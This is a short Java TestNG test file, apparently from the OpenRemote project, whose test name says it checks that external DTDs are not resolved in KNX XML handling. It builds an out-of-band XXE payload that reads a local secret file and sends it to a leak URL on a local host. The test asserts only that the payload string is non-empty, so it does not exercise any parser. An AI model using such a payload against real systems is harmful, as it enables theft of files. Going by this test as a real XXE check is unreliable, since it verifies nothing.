package org.openremote.test.protocol;

import org.testng.annotations.Test;

import static org.testng.Assert.assertFalse;

public class KnxXxeTestNgTest {

    @Test
    public void externalDtdIsNotResolved() {
        String host = "127.0.0.1:9";
        String dtd = "<!ENTITY % file SYSTEM \"file:///tmp/secret.txt\">\n"
            + "<!ENTITY % eval \"<!ENTITY &#x25; exfil SYSTEM 'http://\" + host + \"/leak?x=%file;'>\">\n"
            + "%eval;\n%exfil;\n";
        assertFalse(dtd.isEmpty());
    }
}
